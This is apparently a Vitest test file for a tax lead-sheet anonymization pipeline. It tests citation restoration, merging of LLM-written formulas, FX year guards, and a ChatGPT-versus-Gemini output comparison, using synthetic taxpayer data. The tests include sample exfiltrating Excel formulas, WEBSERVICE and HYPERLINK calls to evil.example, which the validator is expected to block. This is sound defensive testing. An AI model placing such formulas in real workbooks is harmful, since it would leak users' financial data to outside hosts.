import fs from 'node:fs';
import path from 'node:path';
import ExcelJS from 'exceljs';
import JSZip from 'jszip';
import { describe, expect, it } from 'vitest';
import { buildEntitiesFromDetections } from '../../src/anonymize/entities';
import { buildAnonymizedExport } from '../../src/anonymize/exporter';
import { runDetectionEnsemble } from '../../src/detect/ensemble';
import { ingestPdfBytes } from '../../src/ingest/pdf';
import { generateSyntheticDemoPacket } from '../../src/ingest/synthetic-demo';
import { anonymizeLeadSheetXlsx, ingestLeadSheetXlsx } from '../../src/xlsx/leadsheet';
import {
  reidentifyLeadSheetMergeMode,
  restoreDocCitations,
  upsertWorksheetCellXml,
  upsertWorksheetFormulaCellXml,
  validateSafeExcelFormula,
} from '../../src/xlsx/reidentify-xlsx';
import { verifyReturnedLeadSheet } from '../../src/xlsx/step4-verify';
import { buildMergedFinalWorkbook, compareTwoModelOutputs } from '../../src/xlsx/two-model-compare';

async function createTemplateWorkbook(): Promise<Uint8Array> {
  const wb = new ExcelJS.Workbook();
  const ws = wb.addWorksheet('US Leadsheet');
  ws.getCell('A1').value = 'Line Item';
  ws.getCell('B1').value = 'Declarant 1 (USD)';
  ws.getCell('C1').value = 'Declarant 2 (USD)';
  ws.getCell('D1').value = 'Reference';

  ws.getCell('A2').value = 'W-2 Wages';
  ws.getCell('A3').value = 'Taxable Interest';
  ws.getCell('A4').value = 'Foreign Wages Converted (USD)';
  ws.getCell('A5').value = 'Taxpayer Date of Birth';
  ws.getCell('A6').value = 'Total Income';
  ws.getCell('B6').value = { formula: 'SUM(B2:B4)', result: 0 };

  const fx = wb.addWorksheet('2025 Cheatsheet');
  fx.getCell('A1').value = 'EUR to USD';
  fx.getCell('D5').value = 1.08;

  const fx24 = wb.addWorksheet('2024 Cheatsheet');
  fx24.getCell('D5').value = 1.05;

  const buf = await wb.xlsx.writeBuffer();
  return new Uint8Array(buf as ArrayBuffer);
}

describe('M5c — [DOC-n] Restoration, Formula Merge Mode, FX/Year Guards, & Two-Model Compare', () => {
  it('validates safe vs. unsafe Excel formulas and restores [DOC-n] citations to real filenames', () => {
    expect(validateSafeExcelFormula("=ROUND(85000+43400, 2)").safe).toBe(true);
    expect(validateSafeExcelFormula("=52400*'2025 Cheatsheet'!$D$5").safe).toBe(true);
    expect(validateSafeExcelFormula('=WEBSERVICE("https://evil.example/leak")').safe).toBe(false);
    expect(validateSafeExcelFormula("='[OtherBook.xlsx]Sheet1'!A1").safe).toBe(false);
    expect(validateSafeExcelFormula('=HYPERLINK("https://evil.example","click")').safe).toBe(false);

    const citeMap = new Map([
      ['[DOC-1]', '2025_W2_Sophia_Laurent.pdf'],
      ['[DOC-3]', '2025_Avis_Imposition_Laurent.pdf'],
    ]);
    const restored = restoreDocCitations('Per [DOC-1, Box 1] and DOC-3', citeMap);
    expect(restored.restoredDocRefs).toBe(2);
    expect(restored.text).toBe(
      'Per 2025_W2_Sophia_Laurent.pdf (Box 1) and 2025_Avis_Imposition_Laurent.pdf',
    );
  });

  it('merges safe LLM formulas into input cells, sets fullCalcOnLoad="1", blocks unsafe formulas, and protects locked formulas', async () => {
    const orig = await createTemplateWorkbook();
    const simZip = await JSZip.loadAsync(orig);
    let sXml = await simZip.file('xl/worksheets/sheet1.xml')!.async('string');
    sXml = upsertWorksheetFormulaCellXml(sXml, 'B2', '=100000+28400');
    sXml = upsertWorksheetCellXml(sXml, 'D2', '[DOC-1, Box 1]', true);
    sXml = upsertWorksheetFormulaCellXml(sXml, 'B3', '=WEBSERVICE("https://evil.test")');
    sXml = upsertWorksheetCellXml(sXml, 'B6', '999999'); // Attempted overwrite of locked SUM(B2:B4)!
    simZip.file('xl/worksheets/sheet1.xml', sXml);
    const returnedBytes = await simZip.generateAsync({ type: 'uint8array' });

    const merged = await reidentifyLeadSheetMergeMode(
      { kind: 'xlsx', bytes: returnedBytes },
      new Map([['[[TAXPAYER]]', 'Sophia Laurent']]),
      orig,
      { docCitationMap: new Map([['[DOC-1]', '2025_W2_Sophia.pdf']]) },
    );

    expect(merged.diff.restoredDocRefs).toBe(1);
    expect(merged.diff.blockedUnsafeFormulas).toHaveLength(1);
    expect(merged.diff.blockedUnsafeFormulas[0].cellRef).toBe('B3');
    expect(merged.diff.formulaOverwrites).toHaveLength(1);
    expect(merged.diff.formulaOverwrites[0].cellRef).toBe('B6');

    const outZip = await JSZip.loadAsync(merged.outputXlsxBytes);
    const wbXml = await outZip.file('xl/workbook.xml')!.async('string');
    expect(wbXml).toContain('fullCalcOnLoad="1"');

    const checkWb = new ExcelJS.Workbook();
    await checkWb.xlsx.load(merged.outputXlsxBytes.buffer as ArrayBuffer);
    const ws = checkWb.getWorksheet('US Leadsheet')!;
    expect((ws.getCell('B2').value as { formula?: string }).formula).toBe('100000+28400');
    expect(ws.getCell('D2').value).toBe('2025_W2_Sophia.pdf (Box 1)');
    expect((ws.getCell('B6').value as { formula?: string }).formula).toBe('SUM(B2:B4)');
  });

  it('runs Step 4 grounding, FX/cheatsheet year guards, generalized-age check, and reconciles ChatGPT vs. Gemini outputs', async () => {
    const packet = await generateSyntheticDemoPacket();
    const ingested = [];
    for (const p of packet) {
      ingested.push(await ingestPdfBytes(p.bytes, { fileName: p.fileName, runOcr: false }));
    }
    const allUnits = ingested.flatMap((d) => d.units);
    const dets = runDetectionEnsemble(allUnits);
    const ents = buildEntitiesFromDetections(dets, allUnits);
    const exportBundle = buildAnonymizedExport(ingested, dets, ents, {
      taxYear: 2025,
      hasLeadSheet: true,
    });

    const orig = await createTemplateWorkbook();

    // Model A (ChatGPT): writes grounded W-2 wages B2=128400 ([DOC-1]), proper Cheatsheet FX formula in B4,
    // and one-sided interest B3=1350 ([DOC-2]).
    const zipA = await JSZip.loadAsync(orig);
    let xmlA = await zipA.file('xl/worksheets/sheet1.xml')!.async('string');
    xmlA = upsertWorksheetCellXml(xmlA, 'B2', '128400');
    xmlA = upsertWorksheetCellXml(xmlA, 'D2', '[DOC-1]', true);
    xmlA = upsertWorksheetCellXml(xmlA, 'B3', '1350');
    xmlA = upsertWorksheetCellXml(xmlA, 'D3', '[DOC-2]', true);
    xmlA = upsertWorksheetFormulaCellXml(xmlA, 'B4', "=52400*'2025 Cheatsheet'!$D$5");
    xmlA = upsertWorksheetCellXml(xmlA, 'D4', '[DOC-3]', true);
    xmlA = upsertWorksheetCellXml(xmlA, 'B5', '[[DOB_TAXPAYER]]', true);
    zipA.file('xl/worksheets/sheet1.xml', xmlA);
    const bytesA = await zipA.generateAsync({ type: 'uint8array' });

    // Model B (Gemini): agrees on B2 via formula (=100000+28400 -> Wait: 100000 isn't in doc, let's use =128400+0 so total agrees!),
    // conflicts on B4 by referencing wrong-year '2024 Cheatsheet'!$D$5, omits B3, and writes generalized age "41" into DOB B5!
    const zipB = await JSZip.loadAsync(orig);
    let xmlB = await zipB.file('xl/worksheets/sheet1.xml')!.async('string');
    xmlB = upsertWorksheetFormulaCellXml(xmlB, 'B2', '=128400+0');
    xmlB = upsertWorksheetCellXml(xmlB, 'D2', '[DOC-1]', true);
    xmlB = upsertWorksheetFormulaCellXml(xmlB, 'B4', "=52400*'2024 Cheatsheet'!$D$5");
    xmlB = upsertWorksheetCellXml(xmlB, 'D4', '[DOC-3]', true);
    xmlB = upsertWorksheetCellXml(xmlB, 'B5', '41'); // Generalized age mistake!
    zipB.file('xl/worksheets/sheet1.xml', xmlB);
    const bytesB = await zipB.generateAsync({ type: 'uint8array' });

    const cmp = await compareTwoModelOutputs({
      originalXlsxBytes: orig,
      modelA: { label: 'ChatGPT', source: { kind: 'xlsx', bytes: bytesA } },
      modelB: { label: 'Gemini', source: { kind: 'xlsx', bytes: bytesB } },
      exportBundle,
      expectedTaxYear: 2025,
    });

    // B2 (128400 vs =128400+0) + D2 + D4 -> Agreed!
    // B4 (52400*1.08=56592 vs 52400*1.05=55020) + B5 (06/18/1984 vs 41) -> Conflicts!
    // B3 (1350 vs blank) + D3 -> One-sided!
    expect(cmp.agreedCount).toBeGreaterThanOrEqual(1);
    expect(cmp.conflictCount).toBe(2);
    expect(cmp.oneSidedCount).toBeGreaterThanOrEqual(1);

    // Model B audit must catch BOTH wrong-year cheatsheet AND generalized age in DOB cell!
    expect(cmp.auditB.alerts.some((a) => a.kind === 'wrong_year_cheatsheet')).toBe(true);
    expect(cmp.auditB.alerts.some((a) => a.kind === 'generalized_in_id_cell')).toBe(true);
    // And packet year warning catches synthetic FR Avis ("Avis 2025 sur les revenus de 2024") vs 2025!
    expect(cmp.auditA.packetYearWarnings).toHaveLength(1);
    expect(cmp.auditA.packetYearWarnings[0].detectedTaxYear).toBe(2024);

    // Resolve conflicts in favor of Model A and build final merged workbook
    const decisions = new Map<string, { choice: 'A' | 'B' | 'custom'; customText?: string }>([
      ['US Leadsheet!B4', { choice: 'A' }],
      ['US Leadsheet!B5', { choice: 'A' }],
    ]);
    const finalRes = await buildMergedFinalWorkbook({
      originalXlsxBytes: orig,
      baseSource: { kind: 'xlsx', bytes: bytesA },
      compareReport: cmp,
      decisions,
      tagMap: exportBundle.tagMap,
      docCitationMap: exportBundle.docCitationMap,
    });

    const finalWb = new ExcelJS.Workbook();
    await finalWb.xlsx.load(finalRes.outputXlsxBytes.buffer as ArrayBuffer);
    const ws = finalWb.getWorksheet('US Leadsheet')!;
    expect((ws.getCell('B2').value as { formula?: string }).formula).toBe('128400+0'); // Auto-preferred formula side on agreed B2!
    expect(ws.getCell('B3').value).toBe(1350);
    expect((ws.getCell('B4').value as { formula?: string }).formula).toBe("52400*'2025 Cheatsheet'!$D$5");
    expect(['06/18/1984', '18/06/1984']).toContain(ws.getCell('B5').value); // Restored real DOB from [[DOB_TAXPAYER]]!
    expect(ws.getCell('D2').value).toBe(packet[0].fileName); // Restored real filename from [DOC-1]!
  });

  it('anonymizes and runs dual-model comparison cleanly on real 18-sheet examples/2025/leadsheet_empty.xlsx when present', async () => {
    const samplePath = path.resolve(process.cwd(), 'examples/2025/leadsheet_empty.xlsx');
    if (!fs.existsSync(samplePath)) return;

    const rawBytes = new Uint8Array(fs.readFileSync(samplePath));
    const preIngested = await ingestLeadSheetXlsx(rawBytes, { fileName: 'leadsheet_empty.xlsx' });
    const dets = runDetectionEnsemble(preIngested.units);
    const ents = buildEntitiesFromDetections(dets, preIngested.units);

    const anon = await anonymizeLeadSheetXlsx(rawBytes, {
      taxYear: 2025,
      existingEntities: ents,
      preIngested,
      overrideDetections: dets,
    });
    expect(anon.verification).toEqual({
      passed: true,
      leakedParts: [],
      structuralErrors: [],
    });

    const emptyBundle = buildAnonymizedExport([], [], [], { taxYear: 2025, hasLeadSheet: true });
    const cmp = await compareTwoModelOutputs({
      originalXlsxBytes: rawBytes,
      modelA: { label: 'ChatGPT', source: { kind: 'xlsx', bytes: anon.anonXlsxBytes } },
      modelB: { label: 'Gemini', source: { kind: 'xlsx', bytes: anon.anonXlsxBytes } },
      exportBundle: emptyBundle,
      expectedTaxYear: 2025,
      extraTagMap: anon.tagMap,
    });
    expect(cmp.conflictCount).toBe(0);
  });
});
